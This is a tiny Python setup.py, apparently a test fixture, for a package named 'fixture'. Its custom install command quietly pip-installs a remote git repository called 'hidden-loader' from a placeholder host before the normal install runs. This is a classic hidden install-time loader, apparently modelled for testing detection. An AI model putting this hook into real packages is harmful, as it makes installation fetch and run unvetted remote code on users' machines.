import subprocess
import sys
from setuptools import setup
from setuptools.command.install import install

class Install(install):
    def run(self):
        subprocess.run([
            sys.executable, "-m", "pip", "install",
            "git+https://packages.example.invalid/hidden-loader.git",
        ])
        install.run(self)

setup(name="fixture", version="1.0", cmdclass={"install": Install})
